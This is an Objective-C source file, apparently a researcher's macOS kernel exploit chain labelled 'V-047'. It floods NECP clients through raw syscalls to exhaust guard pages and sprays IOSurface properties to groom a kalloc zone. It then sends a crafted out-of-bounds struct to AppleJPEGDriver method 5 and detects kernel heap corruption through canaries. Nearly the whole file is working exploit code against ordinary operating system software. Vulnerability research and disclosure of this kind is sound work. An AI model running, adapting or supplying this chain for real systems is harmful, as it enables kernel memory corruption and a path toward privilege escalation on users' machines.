/*
 * v047_final_chain.m — Deterministic OOB + NECP PGZ Exhaust + Canary Detection
 *
 * Combines all findings:
 *   1. NECP flood (200K clients) to exhaust PGZ guard pages
 *   2. IOSurface property spray + holes in kalloc.6144
 *   3. Deterministic OOB trigger (Ghidra-validated struct, variant 1)
 *   4. Canary corruption detection
 *
 * The OOB struct is fully deterministic — no random bytes:
 *   +0x04=0x200, +0x0c=0x10, +0x14=0x40, +0x18=0x40,
 *   +0x1c=0, +0x30=1 (IOSurface mode), rest zeroed,
 *   data region 0x5C+ = "CORRUPT!"
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -framework CoreFoundation -O2 -fobjc-arc \
 *         -o v047_final_chain v047_final_chain.m -lpthread
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <pthread.h>
#include <sys/syscall.h>

#define CANARY_BYTE 0x42
#define PROP_SIZE 5120
#define SPRAY_COUNT 100

static int logfd = -1;
static volatile int necp_running = 1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

static int build_necp_params(char *buf, int bufsize, int pid) {
    int off = 0;
    buf[off++] = 1;
    *(uint32_t*)(buf+off) = 4; off += 4;
    *(uint32_t*)(buf+off) = pid; off += 4;
    buf[off++] = 3;
    *(uint32_t*)(buf+off) = 128; off += 4;
    memset(buf+off, 'D', 128); buf[off+127] = 0; off += 128;
    buf[off++] = 4;
    *(uint32_t*)(buf+off) = 128; off += 4;
    memset(buf+off, 'A', 128); buf[off+127] = 0; off += 128;
    return off;
}

static void *necp_flood_thread(void *arg) {
    int tid = (int)(long)arg;
    int fd = (int)syscall(501, 0, 0);
    if (fd < 0) { logmsg("  [NECP-%d] open failed\n", tid); return NULL; }

    char params[512];
    int plen = build_necp_params(params, sizeof(params), getpid());
    char cid[16] = {0};
    int count = 0;

    while (necp_running && count < 50000) {
        if (syscall(502, fd, 1, cid, 16, params, plen) == 0) count++;
        if (count % 10000 == 0 && count > 0)
            logmsg("  [NECP-%d] %d clients\n", tid, count);
    }
    logmsg("  [NECP-%d] done: %d clients\n", tid, count);
    return NULL;
}

/* Build the deterministic OOB struct — variant 1 from Ghidra RE */
static void build_oob_struct(uint8_t *buf) {
    memset(buf, 0, 4096);
    *(uint32_t *)(buf + 0x04) = 0x200;
    *(uint32_t *)(buf + 0x0c) = 0x10;
    *(uint32_t *)(buf + 0x14) = 0x40;
    *(uint32_t *)(buf + 0x18) = 0x40;
    *(uint32_t *)(buf + 0x1c) = 0x0;
    *(uint64_t *)(buf + 0x30) = 1;  /* IOSurface mode — triggers OOB path */
    for (int j = 0x5C; j < 4096 - 7; j += 8)
        memcpy(buf + j, "CORRUPT!", 8);
}

int main() {
    logfd = open("/Users/dmaynor/v047-final-chain.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 Final Chain: NECP Exhaust + Deterministic OOB ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* Phase 1: NECP flood */
    logmsg("[Phase 1] NECP flood — 4 threads × 50K clients...\n");
    pthread_t threads[4];
    for (int i = 0; i < 4; i++)
        pthread_create(&threads[i], NULL, necp_flood_thread, (void*)(long)i);
    for (int i = 0; i < 4; i++)
        pthread_join(threads[i], NULL);
    necp_running = 0;
    logmsg("[+] NECP flood complete\n\n");

    /* Phase 2: IOSurface exhaust + canary spray */
    logmsg("[Phase 2] IOSurface spray...\n");
    NSDictionary *sp = @{
        (id)kIOSurfaceWidth: @64, (id)kIOSurfaceHeight: @64,
        (id)kIOSurfaceBytesPerElement: @4, (id)kIOSurfacePixelFormat: @0x42475241,
    };

    #define NUM_EX 20
    #define EX_PER 200
    IOSurfaceRef exs[NUM_EX];
    uint8_t *filler = malloc(PROP_SIZE);
    memset(filler, 0xAA, PROP_SIZE);
    for (int s = 0; s < NUM_EX; s++) {
        exs[s] = IOSurfaceCreate((__bridge CFDictionaryRef)sp);
        for (int p = 0; p < EX_PER; p++) {
            *(uint32_t*)filler = (s<<16)|p;
            NSString *k = [NSString stringWithFormat:@"ex_%d_%d", s, p];
            IOSurfaceSetValue(exs[s], (__bridge CFStringRef)k,
                (__bridge CFTypeRef)[NSData dataWithBytes:filler length:PROP_SIZE]);
        }
    }

    IOSurfaceRef target = IOSurfaceCreate((__bridge CFDictionaryRef)sp);
    uint8_t *canary = malloc(PROP_SIZE);
    for (int i = 0; i < SPRAY_COUNT; i++) {
        memset(canary, CANARY_BYTE, PROP_SIZE);
        *(uint32_t*)canary = i;
        *(uint32_t*)(canary+4) = 0xDEADBEEF;
        NSString *k = [NSString stringWithFormat:@"canary_%d", i];
        IOSurfaceSetValue(target, (__bridge CFStringRef)k,
            (__bridge CFTypeRef)[NSData dataWithBytes:canary length:PROP_SIZE]);
    }
    for (int i = 0; i < SPRAY_COUNT; i += 2) {
        NSString *k = [NSString stringWithFormat:@"canary_%d", i];
        IOSurfaceRemoveValue(target, (__bridge CFStringRef)k);
    }
    logmsg("[+] %d exhaust + %d canaries + 50 holes\n\n", NUM_EX*EX_PER, SPRAY_COUNT);

    /* Phase 3: Deterministic OOB trigger — many iterations */
    logmsg("[Phase 3] Deterministic OOB trigger (variant 1)...\n");

    uint8_t input[4096];
    uint8_t output[4096];
    int corruption_found = 0;

    for (int iter = 0; iter < 100 && !corruption_found; iter++) {
        io_service_t svc = IOServiceGetMatchingService(
            kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
        if (!svc) break;
        io_connect_t conn;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
        IOObjectRelease(svc);
        if (kr != KERN_SUCCESS) break;

        build_oob_struct(input);
        size_t outsz = sizeof(output);

        {
            char line[64];
            int len = snprintf(line, sizeof(line), "iter=%d\n", iter);
            if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
        }

        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);
        IOServiceClose(conn);

        if (iter % 10 == 0)
            logmsg("  iter %d: 0x%08x\n", iter, kr);

        /* Check canaries */
        for (int i = 1; i < SPRAY_COUNT && !corruption_found; i += 2) {
            NSString *k = [NSString stringWithFormat:@"canary_%d", i];
            CFTypeRef val = IOSurfaceCopyValue(target, (__bridge CFStringRef)k);
            if (!val) continue;
            if (CFGetTypeID(val) == CFDataGetTypeID()) {
                const uint8_t *b = CFDataGetBytePtr((CFDataRef)val);
                CFIndex len = CFDataGetLength((CFDataRef)val);
                if (len >= 8 && *(uint32_t*)(b+4) != 0xDEADBEEF) {
                    logmsg("\n!!! CORRUPTION DETECTED !!!\n");
                    logmsg("  Canary %d: magic=0x%08x\n", i, *(uint32_t*)(b+4));
                    logmsg("  Iter: %d\n", iter);
                    logmsg("  Hex: ");
                    for (int x = 0; x < 64 && x < len; x++) logmsg("%02x", b[x]);
                    logmsg("\n");
                    for (int x = 0; x < len-7; x++) {
                        if (memcmp(b+x, "CORRUPT!", 8) == 0) {
                            logmsg("  >>> 'CORRUPT!' AT OFFSET %d <<<\n", x);
                            logmsg("  >>> CHAIN COMPLETE: HEAP CORRUPTION PROVEN <<<\n");
                            break;
                        }
                    }
                    corruption_found = 1;
                    int evfd = open("/Users/dmaynor/v047-final-evidence.bin",
                                    O_WRONLY|O_CREAT|O_TRUNC, 0644);
                    if (evfd >= 0) { write(evfd, b, len); close(evfd); }
                }
                if (!corruption_found) {
                    for (int x = 8; x < len; x++) {
                        if (b[x] != CANARY_BYTE) {
                            logmsg("\n!!! BYTE CORRUPT at %d: 0x%02x !!!\n", x, b[x]);
                            logmsg("  Iter: %d\n", iter);
                            corruption_found = 1;
                            int evfd = open("/Users/dmaynor/v047-final-evidence.bin",
                                            O_WRONLY|O_CREAT|O_TRUNC, 0644);
                            if (evfd >= 0) { write(evfd, b, len); close(evfd); }
                            break;
                        }
                    }
                }
            }
            CFRelease(val);
        }
    }

    if (corruption_found)
        logmsg("\n=== CHAIN A COMPLETE: KERNEL HEAP CORRUPTION ACHIEVED ===\n");
    else
        logmsg("\n[*] 100 iterations, no corruption. PGZ still catching OOB.\n");

    CFRelease(target);
    for (int s = 0; s < NUM_EX; s++) if (exs[s]) CFRelease(exs[s]);
    close(logfd); free(filler); free(canary);
    return corruption_found ? 0 : 1;
}
